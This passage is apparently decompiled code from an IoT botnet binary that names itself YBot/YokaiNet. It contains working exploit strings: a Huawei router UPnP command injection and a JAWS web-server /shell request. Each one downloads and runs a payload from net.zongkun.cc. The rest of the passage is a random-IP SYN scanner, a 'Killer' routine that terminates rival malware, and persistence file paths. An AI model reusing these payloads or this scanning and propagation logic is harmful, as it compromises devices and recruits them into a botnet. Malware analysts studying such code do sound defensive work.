            local_730 = 0;
            iVar9 = FUN_00038090();
            if (iVar9 == 0 && local_730 == 0) {
              if (puVar7[2] != 2) {
                if (puVar7[2] != 3) {
                  puVar7[2] = 2;
                  goto LAB_00018990;
                }
                FUN_00035324(puVar8[iVar5 * 0x146]);
                goto LAB_00018c44;
              }
              puVar2 = puVar7 + 0x46;
              FUN_0001fc40(puVar2,
                           "POST /ctrlt/DeviceUpgrade_1 HTTP/1.1\r\nContent-Length: 525\r\nConnection: keep-alive\r\nAccept: */*\r\nAuthorization: Digest username=\"dslf-config\", realm=\"HuaweiHomeGateway\", nonce=\"88645cefb1f9ede0e336e3569d75ee30\", uri=\"/ctrlt/DeviceUpgrade_1\", response=\"3612f843a42db38f48f59d2a3597e19c\", algorithm=\"MD5\", qop=\"auth\", nc=00000001, cnonce=\"248d1a2560100669\"\r\n\r\n<?xml version=\"1.0\" ?><s:Envelope xmlns:s=\"http://schemas.xmlsoap.org/soap/envelope/\" s:encodingStyle=\"http://schemas.xmlsoap.org/soap/encoding/\"><s:Body><u:Upgrade xmlns:u=\"urn:schemas-upnp-org:service:WANPPPConnection:1\"><NewStatusURL>$(/bin/busybox wget -g net.zongkun.cc -l /tmp/.ybot -r HtgywqfUW1oeznWgpKPksPQTK69WyT6AqtmipfUMo9mJageutPOG1AelELkh698s; /bin/busybox chmod 777 * /tmp/.ybot; /tmp/.ybot huawei.exploit)</NewStatusURL><NewDownloadURL>$(echo HUAWEIUPNP)</NewDownloadURL></u:Upgrade></s:Body></s:Envelope>\r\n\r\n"
                          );
              uVar11 = puVar8[iVar5 * 0x146];
              uVar12 = FUN_0001fbbc(puVar2);
              FUN_00038424(uVar11,puVar2,uVar12,0x4000,puVar14);
              FUN_0001fcb0(puVar2,0x400);
              FUN_0001fcb0(puVar7 + 6,0x100);
              FUN_00035324(puVar8[iVar5 * 0x146]);
              FUN_00018378(puVar7);
              uVar12 = 3;
            }
            else {
              FUN_00035324(puVar8[iVar5 * 0x146]);
LAB_00018c44:
              puVar8[iVar5 * 0x146] = 0xffffffff;
              uVar12 = 0;
            }
            puVar7[2] = uVar12;
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x100);
LAB_000186ac:
      puVar14 = (undefined4 *)*local_75c;
    } while (puVar14 == local_748);
  } while( true );
}

// ---- FUN_00018e78 @ 00018e78 ----

void FUN_00018e78(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_00018f7c;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x100);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_00097680;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_00018f7c) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_00018f80 @ 00018f80 ----

void FUN_00018f80(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_00018fb8 @ 00018fb8 ----
void FUN_00018fb8(undefined4 param_1,undefined4 param_2)

{
  undefined2 uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  undefined4 *puVar6;
  undefined4 *puVar7;
  int iVar8;
  uint uVar9;
  undefined4 uVar10;
  undefined4 uVar11;
  undefined4 *puVar12;
  int unaff_r5;
  uint uVar13;
  uint *puVar14;
  undefined1 *unaff_r10;
  undefined4 *puVar15;
  int *local_750;
  uint local_740;
  int local_73c;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  
  local_2c = *DAT_000198e8;
  local_734 = 0;
  DAT_000976b0 = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_000976b0 || DAT_000976b0 == -1) {
    if (local_2c != *DAT_000198e8) {
      FUN_00038940();
    }
    return;
  }
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_00097680 = FUN_000330ec(0);
  DAT_0009a6e0 = (undefined4 *)FUN_000300c0(0x100,0x518);
  puVar6 = DAT_0009a6e0 + 0x14600;
  puVar7 = DAT_0009a6e0;
  do {
    puVar7[2] = 0;
    puVar15 = puVar7 + 0x146;
    *puVar7 = 0xffffffff;
    puVar7 = puVar15;
  } while (puVar6 != puVar15);
  local_734 = 0x100;
  uVar2 = FUN_00038790(2,3,6);
  DAT_000976ac = uVar2;
  if (uVar2 != 0xffffffff) {
    uVar3 = FUN_000353dc(uVar2,3,0);
    FUN_000353dc(uVar2,4,uVar3 | 0x800);
    local_734 = 1;
    iVar4 = FUN_000385e0(DAT_000976ac,0,3,&local_734,4);
    if (iVar4 == 0) {
      do {
        uVar3 = FUN_0001c3dc();
        local_740 = uVar3 & 0xffff;
      } while (((uVar3 & 0xff) << 8 | uVar3 >> 8 & 0xff) < 0x400);
      unaff_r10 = &DAT_00097684;
      uVar2 = 0x18409;
      DAT_00097684 = 0x45;
      DAT_00097686 = 0x2800;
      DAT_00097688 = FUN_0001c3dc();
      DAT_00097698 = (undefined2)uVar3;
      DAT_000976a4 = DAT_000976a4 & 0xf | 0x50;
      DAT_0009768c = 0x640;
      DAT_0009769a = 0x5000;
      DAT_000976a6 = FUN_0001c3dc();
      DAT_000976a5 = DAT_000976a5 | 2;
      local_750 = &DAT_00097680;
      goto LAB_0001919c;
    }
    FUN_00035324(DAT_000976ac);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      uVar1 = FUN_0001c3dc();
      iVar4 = DAT_0009a6e8;
      *(undefined2 *)(unaff_r10 + 4) = uVar1;
      *(int *)(unaff_r10 + 0xc) = iVar4;
      do {
        do {
          while( true ) {
            uVar3 = FUN_0001c3dc();
            uVar13 = uVar3 & 0xff;
            if (0x10 < uVar13) break;
            if ((uVar2 >> uVar13 & 1) == 0) {
              uVar9 = (uVar3 << 0x10) >> 0x18;
LAB_00019554:
              if (uVar9 < 0x40 || uVar13 != 100) {
                if (uVar13 != 0xa9 || uVar9 != 0xff) {
                  if (uVar9 < 0x12 || uVar13 != 0xc6) {
                    if (uVar13 < 0xe0) {
                      if (uVar13 < 0x38) {
                        if (uVar13 < 0x1a) {
                          if (0x10 < uVar13 - 6) goto LAB_00019578;
                          uVar13 = 0x6008c0 >> uVar13;
                        }
                        else {
                          uVar13 = 0x2000009d >> (uVar13 - 0x1a & 0xff);
                        }
                        if ((uVar13 & 1) == 0) goto LAB_00019578;
                      }
                      else if (1 < (uVar13 + 0x2a & 0xff)) goto LAB_00019578;
                    }
                  }
                  else if (0x13 < uVar9) goto LAB_00019578;
                }
              }
              else if (0x7e < uVar9) goto LAB_00019578;
            }
          }
        } while (((uVar13 == 0x38) || (uVar13 == 0x7f)) ||
                (uVar9 = (uVar3 << 0x10) >> 0x18, uVar13 == 0xc0 && uVar9 == 0xa8));
        if (uVar9 < 0x10 || uVar13 != 0xac) goto LAB_00019554;
      } while (uVar9 < 0x20);
LAB_00019578:
      *(uint *)(unaff_r10 + 0x10) = uVar3;
      *(undefined2 *)(unaff_r10 + 10) = 0;
      uVar1 = FUN_00012e74(&DAT_00097684,0x14);
      iVar4 = DAT_000198ec;
      *(undefined2 *)(unaff_r10 + 10) = uVar1;
      *(undefined4 *)(unaff_r10 + 0x18) = *(undefined4 *)(unaff_r10 + 0x10);
      *(undefined2 *)(unaff_r10 + 0x16) = 0x5000;
      *(undefined2 *)(unaff_r10 + 0x24) = 0;
      uVar1 = FUN_00012ed4(iVar4 + -0x14,iVar4,0x1400,0x14);
      *(undefined2 *)(unaff_r10 + 0x24) = uVar1;
      local_694 = *(undefined4 *)(unaff_r10 + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(unaff_r10 + 0x16),2);
      FUN_000384fc(DAT_000976ac,&DAT_00097684,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      local_73c = unaff_r5;
    } while (local_734 < 0x140);
    do {
      iVar4 = 0;
      piVar5 = (int *)FUN_0002165c();
      while( true ) {
        do {
          *piVar5 = 0;
          uVar3 = FUN_00038344(DAT_000976ac,auStack_618,0x5ea,0x4000,0,0);
          puVar7 = DAT_0009a6e0;
          if (((int)uVar3 < 1) || (*piVar5 == 0xb)) goto LAB_000192c8;
        } while ((((uVar3 < 0x28) || ((local_608 != DAT_0009a6e8 || (local_60f != '\x06')))) ||
                 (local_604 != 0x5000)) ||
                ((((local_602 != local_740 || ((local_5f7 & 0x12) != 0x12)) ||
                  ((local_5f7 & 5) != 0)) ||
                 (uVar3 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                           (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                 local_60c !=
                 (uVar3 * 0x1000000 | (uVar3 >> 8 & 0xff) << 0x10 | (uVar3 >> 0x10 & 0xff) << 8 |
                 uVar3 >> 0x18)))));
        if (0xff < iVar4) break;
        puVar6 = DAT_0009a6e0 + iVar4 * 0x146;
        while (puVar6[2] != 0) {
          iVar4 = iVar4 + 1;
          puVar6 = puVar6 + 0x146;
          if (iVar4 == 0x100) goto LAB_000192c8;
        }
        puVar6[3] = local_60c;
        *(undefined2 *)(puVar6 + 4) = 0x5000;
        FUN_00018e78();
      }
LAB_000192c8:
      FUN_00031a70(auStack_718,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar13 = 0;
      uVar3 = 0;
      local_734 = 0;
      do {
        puVar14 = puVar7 + local_734 * 0x146;
        if (puVar14[2] != 0) {
          if (*local_750 - puVar14[1] < 6) {
            if (puVar14[2] - 1 < 3) {
              iVar4 = FUN_000387b0();
              uVar9 = *puVar14;
              if ((int)uVar13 < (int)uVar9) {
                uVar13 = uVar9;
              }
              (&local_698)[iVar4] = (&local_698)[iVar4] | 1 << (uVar9 & 0x1f);
            }
            else {
              iVar4 = FUN_000387b0();
              uVar9 = *puVar14;
              if ((int)uVar3 < (int)uVar9) {
                uVar3 = uVar9;
              }
              auStack_718[iVar4] = auStack_718[iVar4] | 1 << (uVar9 & 0x1f);
            }
          }
          else {
            FUN_00035324(puVar7[local_734 * 0x146]);
            *puVar14 = 0xffffffff;
            puVar14[2] = 0;
            FUN_0001fcb0(puVar14 + 6,0x100);
          }
        }
        local_734 = local_734 + 1;
        puVar7 = DAT_0009a6e0;
      } while (local_734 < 0x100);
      if ((int)uVar3 < (int)uVar13) {
        uVar3 = uVar13;
      }
      local_720 = 0;
      uStack_71c = 0;
      local_728 = 1;
      uStack_724 = 0;
      FUN_00037220(uVar3 + 1,auStack_718,&local_698,0,&local_728);
      iVar4 = FUN_000330ec(0);
      local_734 = 0;
      *local_750 = iVar4;
      do {
        iVar4 = local_734;
        puVar7 = DAT_0009a6e0;
        puVar6 = DAT_0009a6e0 + local_734 * 0x146;
        if (DAT_0009a6e0[local_734 * 0x146] != -1) {
          iVar8 = FUN_000387b0();
          if (((&local_698)[iVar8] & 1 << (puVar7[iVar4 * 0x146] & 0x1f)) == 0) {
LAB_00019488:
            iVar8 = FUN_000387b0();
            if (((auStack_718[iVar8] & 1 << (puVar7[iVar4 * 0x146] & 0x1f)) != 0) &&
               (puVar6[2] != 0)) {
              puVar15 = puVar6 + 6;
              do {
                if (puVar6[5] == 0x100) {
                  FUN_000317c0(puVar15,puVar6 + 0x16,0xc0);
                  puVar6[5] = 0xc0;
                }
                *piVar5 = 0;
                iVar8 = FUN_00018f80(*puVar6,(int)puVar15 + puVar6[5],0x100 - puVar6[5],0x4000);
                if (iVar8 == 0) {
                  *piVar5 = 0x68;
LAB_00019798:
                  if (puVar6[2] != 2) {
                    FUN_00035324(*puVar6);
                    puVar7[iVar4 * 0x146] = 0xffffffff;
                    puVar6[2] = 0;
                    FUN_0001fcb0(puVar15,0x100);
                    break;
                  }
                  FUN_00035324(*puVar6);
                  FUN_00018e78(puVar6);
                }
                else {
                  if (iVar8 == -1) {
                    if (*piVar5 != 0xb) goto LAB_00019798;
                    break;
                  }
                  puVar6[5] = puVar6[5] + iVar8;
                  puVar6[1] = *local_750;
                  iVar8 = FUN_0001fbbc(puVar15);
                  *(undefined1 *)((int)puVar6 + iVar8 + 0x18) = 0;
                }
              } while (puVar6[2] != 0);
            }
          }
          else {
            puVar15 = &local_72c;
            local_72c = 4;
            local_730 = 0;
            iVar8 = FUN_00038090();
            if (iVar8 == 0 && local_730 == 0) {
              if (puVar6[2] != 2) {
                if (puVar6[2] != 3) {
                  puVar6[2] = 2;
                  goto LAB_00019488;
                }
                FUN_00035324(puVar7[iVar4 * 0x146]);
                goto LAB_0001971c;
              }
              puVar12 = puVar6 + 0x46;
              FUN_0001fc40(puVar12,
                           "GET /shell?cd+/tmp;rm+-rf+*;wget+http://net.zongkun.cc/8KJapape4w3Y2OagCxOFJ23CgjkWQc8au1EN6Mik0DwAugaSGcbiWt33hHVkeZx1+-O+/tmp/jaws;sh+/tmp/jaws HTTP/1.1\r\nUser-Agent: Hello, world\r\nHost: 127.0.0.1:80\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8\r\nConnection: keep-alive\r\n\r\n"
                          );
              uVar10 = puVar7[iVar4 * 0x146];
              uVar11 = FUN_0001fbbc(puVar12);
              FUN_00038424(uVar10,puVar12,uVar11,0x4000,puVar15);
              FUN_0001fcb0(puVar12,0x400);
              FUN_0001fcb0(puVar6 + 6,0x100);
              FUN_00035324(puVar7[iVar4 * 0x146]);
              FUN_00018e78(puVar6);
              uVar11 = 3;
            }
            else {
              FUN_00035324(puVar7[iVar4 * 0x146]);
LAB_0001971c:
              puVar7[iVar4 * 0x146] = 0xffffffff;
              uVar11 = 0;
            }
            puVar6[2] = uVar11;
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x100);
LAB_0001919c:
      unaff_r5 = *local_750;
    } while (unaff_r5 == local_73c);
  } while( true );
}

// ---- FUN_000198f0 @ 000198f0 ----

undefined4 FUN_000198f0(int param_1)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  undefined *puVar4;
  undefined4 *puVar5;
  
  puVar5 = (undefined4 *)&UNK_00081a40;
  puVar4 = &DAT_00079430;
  iVar1 = param_1;
  do {
    while (iVar1 = FUN_000326d0(iVar1,puVar4), iVar1 == 0) {
      puVar5 = puVar5 + 1;
      puVar4 = (undefined *)*puVar5;
      iVar1 = param_1;
      if (puVar4 == (undefined *)0x0) {
        return 0;
      }
    }
    iVar2 = FUN_00031e30(puVar4);
  } while ((*(char *)(iVar1 + iVar2) != '\0') &&
          ((uVar3 = (uint)(byte)(*(char *)(iVar1 + iVar2) - 0x20), iVar1 = iVar1 + 1, 9 < uVar3 ||
           ((0x285U >> uVar3 & 1) == 0))));
  return 1;
}

// ---- FUN_00019978 @ 00019978 ----

undefined4 FUN_00019978(char *param_1,int param_2)

{
  byte bVar1;
  int iVar2;
  int *piVar3;
  int iVar4;
  byte *pbVar5;
  byte *pbVar6;
  
  iVar2 = FUN_00031e30(param_2);
  if (iVar2 == 0) {
    return 1;
  }
  if (*param_1 == '\0') {
    return 0;
  }
  do {
    pbVar5 = (byte *)(param_1 + -1);
    iVar4 = 0;
    pbVar6 = (byte *)(param_2 + -1);
    while( true ) {
      pbVar5 = pbVar5 + 1;
      bVar1 = *pbVar5;
      if (bVar1 == 0) break;
      piVar3 = (int *)FUN_000216c4();
      pbVar6 = pbVar6 + 1;
      if (*(int *)(*piVar3 + (uint)bVar1 * 4) != *(int *)(*piVar3 + (uint)*pbVar6 * 4)) break;
      iVar4 = iVar4 + 1;
      if (iVar4 == iVar2) {
        return 1;
      }
    }
    if (iVar2 == iVar4) {
      return 1;
    }
    param_1 = param_1 + 1;
    if (*param_1 == '\0') {
      return 0;
    }
  } while( true );
}

// ---- FUN_00019a08 @ 00019a08 ----

void FUN_00019a08(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  char *pcVar6;
  char *pcVar7;
  undefined4 *puVar8;
  undefined1 local_5a4 [64];
  undefined4 local_564;
  undefined2 uStack_560;
  undefined1 auStack_55e [122];
  undefined1 auStack_4e4 [256];
  int local_3e4;
  int local_3e0;
  int local_3dc;
  undefined1 auStack_2e4 [320];
  char local_1a4 [384];
  int local_24;
  
  local_24 = *DAT_00019e1c;
  FUN_00031a70(local_5a4,0,0x40,0);
  iVar1 = FUN_000335b8(&DAT_00079448);
  if (iVar1 != 0) {
    iVar2 = FUN_00035ff4("/proc/self/exe",auStack_4e4,0xff);
    if (iVar2 == -1) {
      iVar2 = 0;
    }
    else {
      auStack_4e4[iVar2] = 0;
    }
    iVar3 = FUN_00023bb0("/proc/self/comm","r");
    if (iVar3 != 0) {
      iVar4 = FUN_00023790(local_5a4,0x40,iVar3);
      if (iVar4 == 0) {
        local_5a4[0] = 0;
      }
      FUN_0002340c(iVar3);
    }
LAB_00019ac4:
    iVar3 = FUN_000336e0(iVar1);
    if (iVar3 != 0) {
      if (*(byte *)(iVar3 + 0x13) - 0x30 < 10) {
        iVar3 = iVar3 + 0x13;
        iVar4 = FUN_00022b54(iVar3,0,10);
        if (((1 < iVar4) && (iVar5 = FUN_00033e10(), iVar5 != iVar4)) &&
           (iVar5 = FUN_00033e30(), iVar5 != iVar4)) {
          local_564 = DAT_00079448;
          uStack_560 = (undefined2)DAT_0007944c;
          FUN_000389b0(auStack_55e,iVar3,0x7a);
          FUN_00038954(&local_564,&DAT_00079470,0x80);
          iVar5 = FUN_00035ff4(&local_564,&local_3e4,0xff);
          if (((iVar5 != -1) &&
              ((*(undefined1 *)((int)&local_3e4 + iVar5) = 0, iVar2 < 1 ||
               (iVar5 = FUN_00031ba8(&local_3e4,auStack_4e4), iVar5 != 0)))) &&
             ((local_3e4 != 0x6f72702f || ((local_3e0 != 0x2f312f63 || (local_3dc != 0x657865))))))
          {
            local_564 = DAT_00079448;
            uStack_560 = (undefined2)DAT_0007944c;
            FUN_000389b0(auStack_55e,iVar3,0x7a);
            FUN_00038954(&local_564,"/cmdline",0x80);
            local_1a4[0] = '\0';
            iVar3 = FUN_00035cac(&local_564,0);
            if (-1 < iVar3) {
              iVar5 = FUN_00035f2c(iVar3,local_1a4,0x17f);
              FUN_00035324(iVar3);
              if (0 < iVar5) {
                local_1a4[iVar5] = '\0';
                pcVar6 = local_1a4;
                do {
                  pcVar7 = pcVar6 + 1;
                  if (*pcVar6 == '\0') {
                    *pcVar6 = ' ';
                  }
                  pcVar6 = pcVar7;
                } while (pcVar7 != local_1a4 + iVar5);
              }
            }
            puVar8 = (undefined4 *)&UNK_00081a80;
            pcVar6 = "/usr/";
            do {
              iVar3 = FUN_000326d0(&local_3e4,pcVar6);
              if (iVar3 != 0) goto LAB_00019ac4;
              puVar8 = puVar8 + 1;
              pcVar6 = (char *)*puVar8;
            } while (pcVar6 != (char *)0x0);
            iVar3 = FUN_000198f0(&local_3e4);
            if ((iVar3 == 0) && (iVar3 = FUN_000198f0(local_1a4), iVar3 == 0)) {
              puVar8 = (undefined4 *)&UNK_00081b1c;
              pcVar6 = "qtxbot";
              do {
                iVar3 = FUN_00019978(&local_3e4,pcVar6);
                if ((iVar3 != 0) || (iVar3 = FUN_00019978(local_1a4,pcVar6), iVar3 != 0))
                goto LAB_00019c98;
                puVar8 = puVar8 + 1;
                pcVar6 = (char *)*puVar8;
              } while (pcVar6 != (char *)0x0);
              iVar3 = FUN_000326d0(&local_3e4,"(deleted)");
              if ((iVar3 == 0) ||
                 (((iVar3 = FUN_000326d0(&local_3e4,"/tmp/"), iVar3 == 0 &&
                   (iVar3 = FUN_000326d0(&local_3e4,&DAT_00079490), iVar3 == 0)) &&
                  (iVar3 = FUN_000326d0(&local_3e4,"/dev/shm/"), iVar3 == 0)))) goto LAB_00019ac4;
            }
LAB_00019c98:
            iVar3 = FUN_00021a80(iVar4,9);
            if ((iVar3 == 0) &&
               (iVar3 = FUN_000388ac(auStack_2e4,0x140,2,0x140,
                                     "(YBot/Killer) >> killed rival pid=%d exe=%s cmd=%s\n",iVar4,
                                     &local_3e4,local_1a4), 0 < iVar3)) {
              FUN_000360c0(2,auStack_2e4);
            }
          }
        }
      }
      goto LAB_00019ac4;
    }
    FUN_000336a0(iVar1);
  }
  if (local_24 == *DAT_00019e1c) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_00019e20 @ 00019e20 ----

void FUN_00019e20(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  ulonglong uVar1;
  undefined8 uVar2;
  undefined1 auStack_10c [256];
  uint local_c;
  
  local_c = *DAT_0001a014;
  uVar1 = FUN_00031ba8(param_1,"/tmp/.yk",param_3,0);
  if (((((int)uVar1 != 0) && (uVar1 = FUN_00031ba8(param_1,"/tmp/.yk (deleted)"), (int)uVar1 != 0))
      && (uVar1 = FUN_00031ba8(param_1,"/tmp/.YBot"), (int)uVar1 != 0)) &&
     ((((uVar1 = FUN_00031ba8(param_1,"/tmp/.YBot (deleted)"), (int)uVar1 != 0 &&
        (uVar1 = FUN_00031ba8(param_1,"/tmp/.ybot"), (int)uVar1 != 0)) &&
       ((uVar1 = FUN_00031ba8(param_1,"/tmp/.ybot (deleted)"), (int)uVar1 != 0 &&
        ((uVar1 = FUN_00031ba8(param_1,"/var/tmp/.ybotd"), (int)uVar1 != 0 &&
         (uVar1 = FUN_00031ba8(param_1,"/var/tmp/.ybotd (deleted)"), (int)uVar1 != 0)))))) &&
      (uVar1 = FUN_00031ba8(param_1,"/usr/local/bin/.ybotd"), (int)uVar1 != 0)))) {
    uVar1 = FUN_00031ba8(param_1,"/usr/local/bin/.ybotd (deleted)");
    if ((int)uVar1 == 0) {
      uVar1 = uVar1 & 0xffffffff00000000;
    }
    else {
      uVar1 = FUN_00031ba8(param_1,"/tmp/.ybotd");
      if (((((int)uVar1 != 0) &&
           (uVar1 = FUN_00031ba8(param_1,"/tmp/.ybotd (deleted)"), (int)uVar1 != 0)) &&
          (uVar1 = FUN_00031ba8(param_1,"/tmp/.ys"), (int)uVar1 != 0)) &&
         ((uVar1 = FUN_00031ba8(param_1,"/tmp/.ys (deleted)"), (int)uVar1 != 0 &&
          (uVar1 = FUN_00031e90(param_1,"/tmp/YkNet.",0xb), (int)uVar1 != 0)))) {
        uVar2 = FUN_00035ff4("/proc/self/exe",auStack_10c,0xff);
        if ((int)uVar2 == -1) {
          uVar1 = CONCAT44((int)((ulonglong)uVar2 >> 0x20),1);
        }
        else {
          auStack_10c[(int)uVar2] = 0;
          uVar1 = FUN_00031ba8(param_1,auStack_10c);
          if ((int)uVar1 != 0) {
            uVar1 = CONCAT44((int)(uVar1 >> 0x20),1);
          }
        }
      }
    }
  }
  if ((local_c ^ *DAT_0001a014) != 0) {
    FUN_00038940((int)uVar1,(int)(uVar1 >> 0x20),local_c ^ *DAT_0001a014,0);
  }
  return;
}

// ---- FUN_0001a018 @ 0001a018 ----

void FUN_0001a018(undefined4 param_1)

{
  undefined4 uVar1;
  undefined4 uVar2;
  char *pcVar3;
  undefined8 uVar5;
  undefined4 local_13c;
  undefined2 local_138;
  undefined1 auStack_136 [34];
  undefined1 auStack_114 [256];
  uint local_14;
  char *pcVar4;
  
  local_14 = *DAT_0001a0f8;
  local_13c = DAT_00079448;
  local_138 = (undefined2)DAT_0007944c;
  FUN_000389b0(auStack_136,param_1,0x22);
  FUN_00038954(&local_13c,&DAT_00079470,0x28);
  uVar5 = FUN_00035ff4(&local_13c,auStack_114,0xff);
  uVar2 = (undefined4)((ulonglong)uVar5 >> 0x20);
  if ((int)uVar5 != -1) {
    auStack_114[(int)uVar5] = 0;
    uVar5 = FUN_00019e20(auStack_114);
    uVar2 = (undefined4)((ulonglong)uVar5 >> 0x20);
    if ((int)uVar5 != 0) {
      pcVar3 = (char *)&DAT_00096268;
      do {
        pcVar4 = pcVar3 + 4;
        uVar5 = FUN_000326d0(auStack_114,*(undefined4 *)pcVar3);
        uVar2 = (undefined4)((ulonglong)uVar5 >> 0x20);
        if ((int)uVar5 != 0) goto LAB_0001a0d0;
        uVar1 = 0;
        pcVar3 = pcVar4;
      } while (pcVar4 != s_YokaiNet_Key_9F3A2C7D_00096408);
      goto LAB_0001a0d4;
    }
  }
LAB_0001a0d0:
  uVar1 = 1;
LAB_0001a0d4:
  if ((local_14 ^ *DAT_0001a0f8) == 0) {
    return;
  }
  FUN_00038940(uVar1,uVar2,local_14 ^ *DAT_0001a0f8,0);
}

// ---- FUN_0001a0fc @ 0001a0fc ----

undefined4 FUN_0001a0fc(void)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  int extraout_r1;
  int iVar5;
  undefined8 uVar6;
  
  uVar6 = FUN_000335b8(&DAT_00079448);
  iVar4 = (int)((ulonglong)uVar6 >> 0x20);
  iVar1 = (int)uVar6;
  if (iVar1 != 0) {
    while( true ) {
      iVar2 = FUN_000336e0(iVar1,iVar4);
      iVar4 = 0;
      if (iVar2 == 0) break;
      iVar5 = iVar2 + 0x13;
      if (((*(byte *)(iVar2 + 0x13) - 0x30 < 10) &&
          (uVar6 = FUN_00022b54(iVar5), iVar4 = (int)((ulonglong)uVar6 >> 0x20), 1 < (int)uVar6)) &&
         (iVar4 = FUN_0001a018(iVar5), iVar4 == 0)) {
        uVar3 = FUN_00022b54(iVar5,0,10);
        FUN_00021a80(uVar3,9);
        iVar4 = extraout_r1;
      }
    }
    FUN_000336a0(iVar1,0,10);
    return 1;
  }
  return 0;
}

// ---- FUN_0001a194 @ 0001a194 ----

void FUN_0001a194(void)

{
  int iVar1;
  int iVar2;
  
  iVar1 = FUN_00033878();
  if (iVar1 != 0) {
    if (0 < iVar1) {
      DAT_00096428 = iVar1;
    }
    return;
  }
  FUN_0001c098();
  while (iVar1 = FUN_0001a0fc(), iVar1 != 0) {
    FUN_000376a8(20000);
  }
  FUN_00033844();
  iVar1 = DAT_0009642c;
  if (((0 < DAT_0009642c) &&
      (iVar2 = FUN_00021a80(DAT_0009642c,0), iVar1 = DAT_0009642c, iVar2 == -1)) &&
     (iVar1 = FUN_00033878(), iVar1 == 0)) {
    FUN_0001c098();
    FUN_0001fbe0(s_YokaiNet_Key_9F3A2C7D_00096408);
    do {
      FUN_0003482c(2);
      FUN_00019a08();
    } while( true );
  }
  DAT_0009642c = iVar1;
  if (DAT_00096428 < 1) {
    return;
  }
  iVar1 = FUN_00021a80(DAT_00096428,0);
  if (iVar1 != -1) {
    return;
  }
  FUN_0001a194();
  return;
}

// ---- FUN_0001a1d4 @ 0001a1d4 ----

void FUN_0001a1d4(void)

{
  int iVar1;
  int iVar2;
  
  iVar1 = DAT_0009642c;
  if (((0 < DAT_0009642c) &&
      (iVar2 = FUN_00021a80(DAT_0009642c,0), iVar1 = DAT_0009642c, iVar2 == -1)) &&
     (iVar1 = FUN_00033878(), iVar1 == 0)) {
    FUN_0001c098();
    FUN_0001fbe0(s_YokaiNet_Key_9F3A2C7D_00096408);
    do {
      FUN_0003482c(2);
      FUN_00019a08();
    } while( true );
  }
  DAT_0009642c = iVar1;
  if (DAT_00096428 < 1) {
    return;
  }
  iVar1 = FUN_00021a80(DAT_00096428,0);
  if (iVar1 != -1) {
    return;
  }
  FUN_0001a194();
  return;
}

// ---- FUN_0001a258 @ 0001a258 ----

int FUN_0001a258(uint param_1)

{
  bool bVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  bool bVar8;
  int iVar9;
  byte bVar10;
  byte *pbVar11;
  undefined4 *local_2258;
  undefined4 local_2250;
  undefined4 local_224c;
  undefined4 local_2248;
  undefined4 local_2244;
  undefined2 local_2240;
  undefined2 local_223e;
  undefined1 local_223c;
  byte local_2230 [516];
  undefined1 auStack_202c [4096];
  undefined1 auStack_102c [4096];
  int local_2c;
  
  local_2c = *DAT_0001a834;
  FUN_00031a70(auStack_202c,0,0x1000,0);
  FUN_00031a70(auStack_102c,0,0x1000);
  FUN_00031a70(local_2230,0,0x201);
  local_2250 = 0;
  local_224c = 0;
  local_2248 = 0;
  local_2244 = 0;
  FUN_0001fdd4((param_1 & 0xff) << 8 | param_1 >> 8 & 0xff,0x10,&local_2240);
  iVar2 = FUN_0001fbbc(&local_2240);
  if (iVar2 == 2) {
    local_223c = 0;
    local_223e = local_2240;
    local_2240 = 0x3030;
  }
  thunk_FUN_0001d850(3);
  thunk_FUN_0001d850(4);
  thunk_FUN_0001d850(5);
